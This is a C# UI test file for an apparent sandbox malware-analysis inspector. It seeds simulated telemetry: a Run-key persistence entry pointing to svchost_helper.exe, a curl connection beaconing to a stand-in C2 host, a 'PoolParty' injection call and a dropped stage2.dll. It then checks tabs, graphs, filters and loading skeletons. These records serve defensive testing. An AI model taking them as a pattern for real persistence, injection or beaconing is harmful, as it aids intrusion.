            new UnifiedBehaviorEventDto(2001, UnifiedBehaviorDomain.Registry, null, "registry_events", 201, t0.AddSeconds(15), UnifiedSourceMask.EtwAndApi, "SetValue", @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", @"C:\Temp\svchost_helper.exe", true, 1500, 10006, "reg.exe", "RegSetValueExW", "0", 1, 2, ValueName: "InvoiceUpdater", ValueData: @"C:\Temp\svchost_helper.exe", IsPersistence: true),
            new UnifiedBehaviorEventDto(3001, UnifiedBehaviorDomain.Network, null, "network_events", 302, t0.AddSeconds(22), UnifiedSourceMask.EtwAndApi, "TCP", "api.c2.example:8443", "Blocked", true, 1700, 10008, "curl.exe", "connect", "0", 1, 2, Protocol: "TCP", RemotePort: 8443, DomainName: "api.c2.example", IsBlocked: true),
            new UnifiedBehaviorEventDto(4001, UnifiedBehaviorDomain.Api, "memory", "api_events", 601, t0.AddSeconds(8), UnifiedSourceMask.Api, "TpAllocWork", "target_pid=1200, worker_factory=0x1a0", "PoolParty injection primitive", true, 1100, 10002, "powershell.exe", "TpAllocWork", "0x0", 2, 1, ModuleName: "ntdll.dll", CallerModule: "unbacked", ThreadId: 4040),
            new UnifiedBehaviorEventDto(4002, UnifiedBehaviorDomain.Api, "crypto", "api_events", 602, t0.AddSeconds(22), UnifiedSourceMask.Api, "SSL_write", "POST /beacon HTTP/1.1", "Encrypted beacon", false, 1700, 10008, "curl.exe", "SSL_write", "0", 1, 1, ModuleName: "libssl.dll", CallerModule: "curl.exe", ThreadId: 4041),
        ]);
        backend.SetUnifiedEvidence(ReviewSandboxId, 1001,
        [
            new UnifiedBehaviorEvidenceRef("file_events", 101, "ETW", t0.AddSeconds(4), @"Created: C:\Users\admin\AppData\Local\Temp\stage2.dll", "Size: 65536 B"),
            new UnifiedBehaviorEvidenceRef("api_events", 500, "API", t0.AddSeconds(4).AddMilliseconds(40), "ntdll.dll!NtCreateFile -> 0x0", @"path=\??\C:\Users\admin\AppData\Local\Temp\stage2.dll"),
        ]);

        // Seed Timeline with multiple density buckets and events spanning 0..40s.
        List<TimelineDensityBucketDto> tlBuckets = [];
        for (int b = 0; b < 20; b++)
        {
            tlBuckets.Add(new TimelineDensityBucketDto(
                b, t0.AddSeconds(b * 2), t0.AddSeconds((b + 1) * 2),
                TotalCount: (b % 4) + 2, FileCount: 1, RegistryCount: 1, NetworkCount: 0, ApiCount: 1, SignalCount: b == 4 ? 1 : 0,
                MaxSeverity: b == 4 ? TelemetrySignalSeverity.Critical : TelemetrySignalSeverity.Info));
        }

        List<TimelineEventDto> tlEvents =
        [
            new(1, t0.AddSeconds(4), "File", "Created", @"C:\Users\admin\AppData\Local\Temp\stage2.dll", null, 1100, 10002, "powershell.exe", TelemetrySignalSeverity.Low, TelemetryTrustLevel.GuestReported, TelemetrySource.LiveKernel),
            new(2, t0.AddSeconds(8), "Api", "TpAllocWork", "target_pid=1200", null, 1100, 10002, "powershell.exe", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.GuestReported, TelemetrySource.UserApiHook),
            new(3, t0.AddSeconds(15), "Registry", "SetValue", @"HKCU\...\Run\InvoiceUpdater", null, 1500, 10006, "reg.exe", TelemetrySignalSeverity.Medium, TelemetryTrustLevel.GuestReported, TelemetrySource.LiveKernel),
            new(4, t0.AddSeconds(22), "Network", "TCP", "api.c2.example:8443", null, 1700, 10008, "curl.exe", TelemetrySignalSeverity.High, TelemetryTrustLevel.GuestReported, TelemetrySource.LiveKernel),
        ];

        backend.SetTimeline(ReviewSandboxId, new SandboxTimelineResponse(
            SandboxId: ReviewSandboxId,
            Page: 1,
            PageSize: 500,
            TotalCount: 600,
            TotalPages: 2,
            LastSequence: 400,
            SessionStartUtc: t0,
            SessionEndUtc: t0.AddSeconds(40),
            ProcessSpans: procs.Take(6).Select((p, idx) => new TimelineProcessSpanDto(
                InspectorViewModel.GetProcessItemKey(p), p.ProcessId, p.ParentProcessId, p.ProcessStartKey, p.ImageName, p.ImagePath,
                p.StartedAtUtc, p.ExitedAtUtc, p.IsAlive, p.IsTrackedRoot, idx == 0 ? 0 : 1,
                idx == 1 ? TelemetrySignalSeverity.Critical : TelemetrySignalSeverity.Info,
                SignalCount: idx == 1 ? 2 : 0)).ToList(),
            DensityBuckets: tlBuckets,
            Events: tlEvents));

        using var rail = new RecordingRailSessionController();
        using var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false)
        {
            Width = 1160,
            Height = 700,
        };
        window.Show();
        try
        {
            await viewModel.RefreshStateAsync();
            viewModel.NavigateInspectorCommand.Execute(null);
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(viewModel.Inspector.SelectedSandbox);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);

            InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);

            // 1. Primary Tab Order (10 flattened top-level tabs) & Live Analysis (P2 + Slim 4px C2)
            List<string> tabLabels = inspectorView.GetVisualDescendants()
                .OfType<Button>()
                .Where(b => b.Classes.Contains("InspectorNavTab"))
                .Select(b => b.GetVisualDescendants().OfType<TextBlock>().FirstOrDefault()?.Text ?? string.Empty)
                .ToList();
            Assert.Equal(["行为检测", "实时分析", "报告", "关系图", "衍生物", "进程树", "文件", "注册表", "网络", "API"], tabLabels);
            Assert.Equal(InspectorTab.Signals, viewModel.Inspector.SelectedTab);

            viewModel.Inspector.SelectTabAnalysisCommand.Execute(null);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);

            // P2 check: zero "部分采集" text anywhere on Live Analysis!
            InspectorAnalysisView analysisView = FindSingleDescendant<InspectorAnalysisView>(inspectorView);
            Assert.DoesNotContain(
                analysisView.GetVisualDescendants().OfType<TextBlock>().Where(tb => tb.IsEffectivelyVisible),
                tb => (tb.Text ?? string.Empty).Contains("部分采集", StringComparison.Ordinal));

            // C2 Slim 4px Score Chart: bare wheel MUST NOT hijack scrolling; Ctrl+Wheel zooms X; AutoFitY & ResetZoom work!
            ScoreTimelineCanvas scoreChart = Assert.Single(analysisView.GetVisualDescendants().OfType<ScoreTimelineCanvas>());
            double xSpanBefore = scoreChart.ViewXMax - scoreChart.ViewXMin;
            Point? chartOrigin = scoreChart.TranslatePoint(new Point(0, 0), window);
            Assert.NotNull(chartOrigin);
            Point chartCenter = chartOrigin.Value + new Point(scoreChart.Bounds.Width * 0.5, scoreChart.Bounds.Height * 0.45);

            // Bare wheel -> must NOT zoom X!
            window.MouseWheel(chartCenter, new Vector(0, 2), RawInputModifiers.None);
            PumpUi(window);
            Assert.Equal(xSpanBefore, scoreChart.ViewXMax - scoreChart.ViewXMin, precision: 2);

            // Ctrl+Wheel -> zooms X cleanly!
            window.MouseWheel(chartCenter, new Vector(0, 2), RawInputModifiers.Control);
            PumpUi(window);
            Assert.True((scoreChart.ViewXMax - scoreChart.ViewXMin) < xSpanBefore - 0.5, "Ctrl+Wheel must zoom ScoreTimelineCanvas X-axis.");
            Assert.True(scoreChart.IsZoomed);

            scoreChart.ResetZoom();
            PumpUi(window);
            Assert.False(scoreChart.IsZoomed);

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "redesign-analysis-light.png");

            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "redesign-analysis-dark.png");

            viewModel.Settings.SetThemeLightCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            // 2. Report Tab (#2 right after Live Analysis) with quiet P2 telemetry integrity metadata footer!
            viewModel.Inspector.SelectTabReportCommand.Execute(null);
            PumpUi(window);
            InspectorReportView reportView = FindSingleDescendant<InspectorReportView>(inspectorView);
            Assert.Contains(
                reportView.GetVisualDescendants().OfType<TextBlock>().Where(tb => tb.IsEffectivelyVisible),
                tb => string.Equals(tb.Text, Loc.Instance.InspectorReportTelemetryPartial, StringComparison.Ordinal));
            CaptureIfRequested(window, screenshotDir, "redesign-report-light.png");

            // 3. G2 Causal Swimlane Graph: 26 nodes zero pairwise AABB overlap + zero-jump live arrival + 20fps ambient float auto-pause!
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);
            BehaviorGraphCanvas graphCanvas = FindSingleDescendant<BehaviorGraphCanvas>(inspectorView);
            IReadOnlyList<BehaviorGraphNode> initialNodes = viewModel.Inspector.GraphModel.Nodes;
            Assert.Equal(26, initialNodes.Count);
            AssertZeroGraphOverlaps(graphCanvas, initialNodes);

            // Physics timer MUST stay false at rest; Ambient float MUST run at 20fps when visible, animations on, <= 60 nodes!
            Assert.False(graphCanvas.IsPhysicsTimerRunning);
            Assert.True(graphCanvas.IsAmbientFloatRunning);

            // Record all 26 existing BasePositions, then push 4 brand-new live nodes -> existing 26 MUST NOT jump, and all 30 have 0 overlaps!
            Dictionary<string, Point> anchoredBefore = initialNodes.ToDictionary(static n => n.Id, static n => n.BasePosition, StringComparer.Ordinal);
            List<BehaviorGraphNode> extendedNodes = [.. initialNodes];
            List<BehaviorGraphEdge> extendedEdges = [.. viewModel.Inspector.GraphModel.Edges];
            for (int k = 1; k <= 4; k++)
            {
                string newId = $"live-node-{k}";
                extendedNodes.Add(new BehaviorGraphNode
                {
                    Id = newId,
                    Kind = BehaviorGraphNodeKind.File,
                    Label = $"live_drop_{k}.bin",
                    SubLabel = "新建",
                });
                extendedEdges.Add(new BehaviorGraphEdge { SourceId = initialNodes[1].Id, TargetId = newId });
            }

            graphCanvas.Graph = new BehaviorGraphModel { Nodes = extendedNodes, Edges = extendedEdges };
            PumpUi(window);

            foreach (BehaviorGraphNode orig in initialNodes)
            {
                Assert.Equal(anchoredBefore[orig.Id], orig.BasePosition);
            }

            AssertZeroGraphOverlaps(graphCanvas, extendedNodes);

            // Ambient float MUST auto-pause when EnableAnimations == false OR when Nodes.Count > 60!
            graphCanvas.EnableAnimations = false;
            PumpUi(window);
            Assert.False(graphCanvas.IsAmbientFloatRunning);
            graphCanvas.EnableAnimations = true;
            PumpUi(window);
            Assert.True(graphCanvas.IsAmbientFloatRunning);

            List<BehaviorGraphNode> crowdNodes = [.. extendedNodes];
            for (int c = 1; c <= 35; c++)
            {
                crowdNodes.Add(new BehaviorGraphNode { Id = $"crowd-{c}", Kind = BehaviorGraphNodeKind.File, Label = $"f_{c}.tmp" });
            }

            graphCanvas.Graph = new BehaviorGraphModel { Nodes = crowdNodes, Edges = extendedEdges };
            PumpUi(window);
            Assert.False(graphCanvas.IsAmbientFloatRunning, "Ambient float must auto-pause above 60 nodes.");

            // Restore normal model for Light + Dark G2 Graph screenshots!
            graphCanvas.Graph = viewModel.Inspector.GraphModel;
            graphCanvas.ResetLayout();
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "redesign-graph-light.png");

            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "redesign-graph-dark.png");

            viewModel.Settings.SetThemeLightCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            // 5. E1 Unified ETW + API Events: zero "融合" anywhere, 全部 / 仅 ETW / 仅 API inclusive filtering,
            //    5 zero-overlap API chips (内存与注入), lazy drawer 原始记录 (2) load, shared Process Scope chip!
            viewModel.Inspector.SelectTabFilesCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            InspectorEventsView eventsView = FindSingleDescendant<InspectorEventsView>(inspectorView);
            Assert.Equal(3, viewModel.Inspector.PagedFiles.Count);
            Assert.Contains(viewModel.Inspector.PagedFiles, f => f.SourceBadgeText == "ETW + API" && f.IsDualSource);
            Assert.Contains(viewModel.Inspector.PagedFiles, f => f.SourceBadgeText == "ETW");
            Assert.Contains(viewModel.Inspector.PagedFiles, f => f.SourceBadgeText == "API");

            // Zero "融合" anywhere in visible Events UI!
            Assert.DoesNotContain(
                inspectorView.GetVisualDescendants().OfType<TextBlock>().Where(tb => tb.IsEffectivelyVisible),
                tb => (tb.Text ?? string.Empty).Contains("融合", StringComparison.Ordinal));

            // Source filter: 仅 ETW (2 rows: ETW+API + ETW), 仅 API (2 rows: ETW+API + API), 全部 (3 rows)!
            viewModel.Inspector.SelectedEventsSourceFilter = viewModel.Inspector.EventsSourceFilterOptions[1]; // etw
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.Equal(2, viewModel.Inspector.PagedFiles.Count);

            viewModel.Inspector.SelectedEventsSourceFilter = viewModel.Inspector.EventsSourceFilterOptions[2]; // api
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.Equal(2, viewModel.Inspector.PagedFiles.Count);

            viewModel.Inspector.SelectedEventsSourceFilter = viewModel.Inspector.EventsSourceFilterOptions[0]; // all
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.Equal(3, viewModel.Inspector.PagedFiles.Count);

            // Click dual-source ETW + API row -> Drawer shows 概览 | 原始记录 (2) -> clicking 原始记录 (2) lazy-loads BOTH raw records!
            InspectorFileRow dualFile = Assert.Single(viewModel.Inspector.PagedFiles, f => f.IsDualSource);
            int evidenceCallsBefore = backend.SentRequests.Count(r => r.Command == IpcCommands.GetUnifiedBehaviorEvidence);
            viewModel.Inspector.SelectFileRowCommand.Execute(dualFile);
            PumpUi(window);

            Assert.True(viewModel.Inspector.HasDetailDrawer);
            Assert.True(viewModel.Inspector.ShowDrawerTabs);
            Assert.Equal(evidenceCallsBefore, backend.SentRequests.Count(r => r.Command == IpcCommands.GetUnifiedBehaviorEvidence));

            await viewModel.Inspector.SelectDrawerRawRecordsTabCommand.ExecuteAsync(null);
            PumpUi(window);
            Assert.Equal(evidenceCallsBefore + 1, backend.SentRequests.Count(r => r.Command == IpcCommands.GetUnifiedBehaviorEvidence));
            Assert.Equal(2, viewModel.Inspector.DrawerEvidenceItems.Count);
            Assert.Contains(viewModel.Inspector.DrawerEvidenceItems, e => e.SourceKind == "ETW");
            Assert.Contains(viewModel.Inspector.DrawerEvidenceItems, e => e.SourceKind == "API");

            CaptureIfRequested(window, screenshotDir, "redesign-events-files-drawer-light.png");

            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "redesign-events-files-drawer-dark.png");

            viewModel.Settings.SetThemeLightCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            // Verify API sub-tab has strictly 5 clean zero-overlap chips: 全部 | 内存与注入 | 加密 | 脚本 | 系统!
            viewModel.Inspector.CloseDetailDrawerCommand.Execute(null);
            viewModel.Inspector.SelectTabApiCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Equal(5, viewModel.Inspector.ApiCategoryChips.Count);
            Assert.Equal(
                ["全部", "内存与注入", "加密", "脚本", "系统"],
                viewModel.Inspector.ApiCategoryChips.Select(c => c.Label).ToList());
            Assert.False(eventsView.FindControl<ComboBox>("FilesSourceFilterCombo")!.IsEffectivelyVisible);

            // Compact 820x560 layout screenshot check for Live Analysis & Events!
            window.Width = 820;
            window.Height = 560;
            viewModel.Inspector.SelectTabAnalysisCommand.Execute(null);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "redesign-analysis-compact-820.png", minWidth: 800, minHeight: 540);

            viewModel.Inspector.SelectTabFilesCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "redesign-events-compact-820.png", minWidth: 800, minHeight: 540);
        }
        finally
        {
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task InspectorLazyMountingTeardownAndDelayedSkeletonsWorkAcrossLightAndDarkAsync()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");

        SandvisorStateDocument seed = CreateSeedState(SandvisorLocalizer.EnglishLanguageCode);
        List<RunningSandboxInfo> running = CreateSeedRunning();
        var backend = new RecordingBackendClient(seed, running);

        DateTimeOffset t0 = DateTimeOffset.UtcNow.AddSeconds(-60);
        backend.SetTelemetry(ReviewSandboxId, CreateRichTelemetrySnapshot(ReviewSandboxId, "7-Zip Review Lab", isRunning: true));

        backend.SetUnifiedEvents(
            ReviewSandboxId,
            [
                new UnifiedBehaviorEventDto(1001, UnifiedBehaviorDomain.Files, null, "file_events", 101, t0.AddSeconds(4), UnifiedSourceMask.EtwAndApi, "Created", @"C:\Users\admin\AppData\Local\Temp\stage2.dll", "NtCreateFile + ETW", true, 2048, 10002, "7z2409-x64.exe", "NtCreateFile", "0x0", 1, 2, SizeOrBytes: 65536, CanExtract: true),
            ]);
        backend.SetUnifiedEvidence(
            ReviewSandboxId,
            1001,
            [
                new UnifiedBehaviorEvidenceRef("file_events", 101, "ETW", t0.AddSeconds(4), @"Created: C:\Users\admin\AppData\Local\Temp\stage2.dll", "Size: 65536 B"),
                new UnifiedBehaviorEvidenceRef("api_events", 500, "API", t0.AddSeconds(4).AddMilliseconds(40), "ntdll.dll!NtCreateFile -> 0x0", @"path=\??\C:\Users\admin\AppData\Local\Temp\stage2.dll"),
            ]);

        List<DetectionFindingDto> findings =
        [
            new("f-gen-1", 1, AstaRuleLayer.Generic, "System.Persistence.RunKey", "g-run", "t-1", TelemetrySignalSeverity.Medium, TelemetryTrustLevel.GuestReported, "Run key persistence", "HKCU Run", ["T1547.001"], 1, t0.AddSeconds(29), t0.AddSeconds(29), "powershell.exe", 3180),
        ];

        backend.SetDetectionAnalysis(
            ReviewSandboxId,
            new DetectionAnalysisResponse(
                SandboxId: ReviewSandboxId,
                BootSeq: 1,
                AnalysisRevision: 1,
                HasData: true,
                IsLegacyUnscored: false,
                CurrentSafetyScore: 76,
                LowestSafetyScore: 72,
                LowestSafetyScoreElapsedSec: 25.0,
                Verdict: DetectionVerdict.Suspicious,
                HardCeiling: 100,
                HasCoverageGap: false,
                CoverageGapReason: null,
                ActiveElapsedSec: 30.0,
                BenignRadarAxes: DetectionRadarAxes.BenignKeys.Select(static k => new DetectionRadarAxisDto(k, 20)).ToList(),
                MaliciousRadarAxes: DetectionRadarAxes.MaliciousKeys.Select(k => new DetectionRadarAxisDto(k, k == DetectionRadarAxes.Ransomware ? 60 : 5)).ToList(),
                AttckHits: [new DetectionAttckHitDto("T1547.001", "Persistence", TelemetrySignalSeverity.Medium, 1, ["f-gen-1"])],
                Slices:
                [
                    new(0, t0, t0.AddSeconds(15), 15.0, 100, 0, false, null, "Asta", []),
                    new(1, t0.AddSeconds(15), t0.AddSeconds(30), 30.0, 76, -24, false, null, "Asta", [new("System.Persistence.RunKey", AstaRuleLayer.Generic, TelemetrySignalSeverity.Medium, 24.0, "Run key persistence")]),
                ],
                Findings: findings,
                ActiveDecisionModelName: "Built-in Offline Baseline",
                IsUsingOfflineBaseline: true));

        backend.SetDetectionReport(
            ReviewSandboxId,
            new DetectionReportResponse(
                SandboxId: ReviewSandboxId,
                ReportRevision: 1,
                HasReport: true,
                CanGenerateInterim: true,
                CooldownRemainingSeconds: 0,
                IsGenerationInProgress: false,
                LatestReport: new DetectionReportDto(
                    ReportId: 1,
                    BootSeq: 1,
                    GeneratedUtc: t0.AddSeconds(45),
                    ReportKind: DetectionReportKind.Final,
                    IsInterim: false,
                    IsStaleAfterOfflineScan: false,
                    ModelProfileId: null,
                    ModelDisplayName: "Built-in Deterministic Summary",
                    IsDeterministicFallback: true,
                    FallbackReason: null,
                    FinalSafetyScore: 76,
                    LowestSafetyScore: 72,
                    Verdict: DetectionVerdict.Suspicious,
                    Kpi: new DetectionReportKpiDto(76, 72, 30.0, 30.0, 6, 4, 1, 1, 1, 2, 1, false, false),
                    ExecutiveSummary: "Sandbox exhibited one persistence registry modification.",
                    Sections: [new DetectionReportSectionDto("Execution Chain", "PowerShell added a Run key entry.")],
                    SummaryParagraphs: ["Sandbox exhibited one persistence registry modification."],
                    CitedFindingIds: ["f-gen-1"],
                    RecommendedActions: ["Inspect startup entry."])));

        TaskCompletionSource? overviewGate = new(TaskCreationOptions.RunContinuationsAsynchronously);
        TaskCompletionSource? summaryGate = null;
        TaskCompletionSource? analysisGate = null;
        TaskCompletionSource? reportGate = null;
        TaskCompletionSource? pageGate = null;
        TaskCompletionSource? evidenceGate = null;

        backend.CustomHandler = async (req, ct) =>
        {
            TaskCompletionSource? activeGate = req.Command switch
            {
                IpcCommands.GetTelemetryOverview => overviewGate,
                IpcCommands.GetSandboxTelemetrySummary => summaryGate,
                IpcCommands.GetDetectionAnalysis => analysisGate,
                IpcCommands.GetDetectionReport => reportGate,
                IpcCommands.QuerySandboxTelemetryPage or IpcCommands.QueryUnifiedBehaviorPage => pageGate,
                IpcCommands.GetUnifiedBehaviorEvidence => evidenceGate,
                _ => null,
            };

            if (activeGate is not null)
            {
                await activeGate.Task.WaitAsync(ct);
            }

            return null;
        };

        using var rail = new RecordingRailSessionController();
        using var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        viewModel.Inspector.SetSkeletonTimingsForTesting(TimeSpan.FromMilliseconds(120), TimeSpan.FromMilliseconds(80));

        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false);
        window.Show();
        try
        {
            await viewModel.RefreshStateAsync();
            PumpUi(window);

            // 1. Cold Overview load EVEN WHEN Sandboxes.Count > 0 (hydrated from state.json at startup):
            //    gates until GetTelemetryOverview finishes, does not flash skeleton before 120ms, suppresses
            //    ShowOverviewStage so InspectorOverviewView doesn't synchronously freeze on partial data, then shows skeleton.
            Assert.NotEmpty(viewModel.Inspector.Sandboxes);
            viewModel.NavigateInspectorCommand.Execute(null);
            Assert.True(viewModel.Inspector.IsOverviewPending);
            Assert.False(viewModel.Inspector.ShowOverviewStage);
            Assert.False(viewModel.Inspector.ShowEmptySandboxesState);
            Assert.False(viewModel.Inspector.ShowOverviewSkeleton);
            PumpUi(window);

            InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);
            Assert.False(inspectorView.IsSet(Visual.OpacityProperty));
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorOverviewView>());
            await WaitUntilAsync(() => viewModel.Inspector.ShowOverviewSkeleton, window);
            ScrollViewer overviewSkeleton = Assert.IsType<ScrollViewer>(inspectorView.FindControl<ScrollViewer>("InspectorOverviewSkeleton"));
            Assert.True(overviewSkeleton.IsVisible);
            Assert.False(inspectorView.FindControl<StackPanel>("InspectorEmptySandboxesState")!.IsVisible);

            CaptureIfRequested(window, screenshotDir, "skeleton-inspector-overview-light.png");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "skeleton-inspector-overview-dark.png");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            PumpUi(window);

            // Complete Overview load -> ONLY InspectorOverviewView mounts; all 6 detail tabs, graph, drawer, filter stay 0!
            overviewGate.TrySetResult();
            overviewGate = null;
            await WaitUntilAsync(() => !viewModel.Inspector.ShowOverviewSkeleton && viewModel.Inspector.ShowOverviewStage, window);

            Assert.Single(inspectorView.GetVisualDescendants().OfType<InspectorOverviewView>());
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorAnalysisView>());
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorReportView>());
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorGraphView>());
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<BehaviorGraphCanvas>());
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorArtifactsView>());
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorEventsView>());
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorDetailDrawerView>());
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorFilterDialogView>());

            // 1b. SpecimenScoreControl renders single-visual Variant E score strips; zero eager SpecimenInlineRename TextBoxes
            //     exist on resting cards, and shared ContextMenu opens/executes cleanly.
            InspectorOverviewView overviewView = FindSingleDescendant<InspectorOverviewView>(inspectorView);
            Assert.Equal(
                viewModel.Inspector.OverviewSandboxes.Count,
                overviewView.GetVisualDescendants().OfType<SpecimenScoreControl>().Count());
            Assert.DoesNotContain(
                overviewView.GetVisualDescendants().OfType<TextBox>(),
                static tb => tb.Classes.Contains("SpecimenInlineRename"));

            Assert.Null(overviewView.ActiveContextMenuForTesting);
            Button stoppedSpecimenButton = Assert.IsType<Button>(
                overviewView.GetVisualDescendants()
                    .OfType<Button>()
                    .First(static b => b.Classes.Contains("OverviewSpecimen") && b.Classes.Contains("Stopped") && b.DataContext is InspectorSandboxOption));
            InspectorSandboxOption stoppedOpt = Assert.IsType<InspectorSandboxOption>(stoppedSpecimenButton.DataContext);
            stoppedSpecimenButton.RaiseEvent(new ContextRequestedEventArgs());
            PumpUi(window);

            ContextMenu openedMenu = Assert.IsType<ContextMenu>(overviewView.ActiveContextMenuForTesting);
            Assert.True(openedMenu.IsOpen);
            MenuItem openMenuItem = Assert.IsType<MenuItem>(openedMenu.Items.Cast<object>().First());
            openMenuItem.RaiseEvent(new global::Avalonia.Interactivity.RoutedEventArgs(MenuItem.ClickEvent));
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsDetailMode);
            Assert.Equal(stoppedOpt.SandboxId, viewModel.Inspector.SelectedSandbox?.SandboxId);
            viewModel.Inspector.ReturnToOverviewCommand.Execute(null);
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsOverviewMode);

            // 2. Drill into sandbox while Summary + Analysis are slow -> arms _summarySkeletonGate BEFORE leaving Overview
            //    (zero empty-state flash), mounts ONLY Behavior Detections (EventsTabHost -> SignalTableView), and shows table skeleton.
            summaryGate = new(TaskCreationOptions.RunContinuationsAsynchronously);
            analysisGate = new(TaskCreationOptions.RunContinuationsAsynchronously);
            InspectorSandboxOption reviewOpt = Assert.Single(viewModel.Inspector.Sandboxes, s => s.SandboxId == ReviewSandboxId);
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(reviewOpt);
            Assert.True(viewModel.Inspector.IsSummaryPending);
            Assert.False(viewModel.Inspector.ShowNoPagedSignals);
            PumpUi(window);

            Assert.Equal(InspectorTab.Signals, viewModel.Inspector.SelectedTab);
            Assert.Single(inspectorView.GetVisualDescendants().OfType<InspectorEventsView>());
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorAnalysisView>());
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorReportView>());
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorGraphView>());
            Assert.Empty(inspectorView.GetVisualDescendants().OfType<InspectorArtifactsView>());

            InspectorEventsView eventsView = FindSingleDescendant<InspectorEventsView>(inspectorView);
            Assert.Single(eventsView.GetVisualDescendants().OfType<InspectorEventsSignalTableView>());
            Assert.Empty(eventsView.GetVisualDescendants().OfType<InspectorEventsProcessTableView>());
            Assert.Empty(eventsView.GetVisualDescendants().OfType<InspectorEventsFileTableView>());
            Assert.Empty(eventsView.GetVisualDescendants().OfType<InspectorEventsRegistryTableView>());
            Assert.Empty(eventsView.GetVisualDescendants().OfType<InspectorEventsNetworkTableView>());
            Assert.Empty(eventsView.GetVisualDescendants().OfType<InspectorEventsApiTableView>());

            await WaitUntilAsync(() => viewModel.Inspector.ShowActiveTableSkeleton, window);
            InspectorEventsSignalTableView signalTableView = FindSingleDescendant<InspectorEventsSignalTableView>(eventsView);
            Assert.True(signalTableView.FindControl<StackPanel>("SignalTableSkeleton")!.IsVisible);
            Assert.False(viewModel.Inspector.ShowNoPagedSignals);

            // 2b. Switch to Live Analysis while Summary + Analysis are still slow -> lazy-mounts Analysis tab and shows Analysis skeleton.
            viewModel.Inspector.SelectTabAnalysisCommand.Execute(null);
            PumpUi(window);
            Assert.Single(inspectorView.GetVisualDescendants().OfType<InspectorAnalysisView>());
            await WaitUntilAsync(() => viewModel.Inspector.ShowAnalysisSkeleton, window);
            InspectorAnalysisView analysisView = FindSingleDescendant<InspectorAnalysisView>(inspectorView);
            Assert.True(analysisView.FindControl<Grid>("AnalysisSkeletonPlaceholder")!.IsVisible);
            Assert.False(viewModel.Inspector.ShowAnalysisWaitingData);

            CaptureIfRequested(window, screenshotDir, "skeleton-inspector-analysis-light.png");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "skeleton-inspector-analysis-dark.png");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            PumpUi(window);

            summaryGate.TrySetResult();
            summaryGate = null;
            analysisGate.TrySetResult();
            analysisGate = null;
            await WaitUntilAsync(() => !viewModel.Inspector.ShowAnalysisSkeleton && viewModel.Inspector.ShowAnalysisActive, window);
            Assert.False(analysisView.FindControl<Grid>("AnalysisSkeletonPlaceholder")!.IsVisible);

            // 3. Report tab: lazy mount + cold Report skeleton.
            reportGate = new(TaskCreationOptions.RunContinuationsAsynchronously);
            viewModel.Inspector.SelectTabReportCommand.Execute(null);
            PumpUi(window);
            InspectorReportView reportView = FindSingleDescendant<InspectorReportView>(inspectorView);
            await WaitUntilAsync(() => viewModel.Inspector.ShowReportSkeleton, window);
            Assert.True(reportView.FindControl<ScrollViewer>("ReportSkeletonPlaceholder")!.IsVisible);

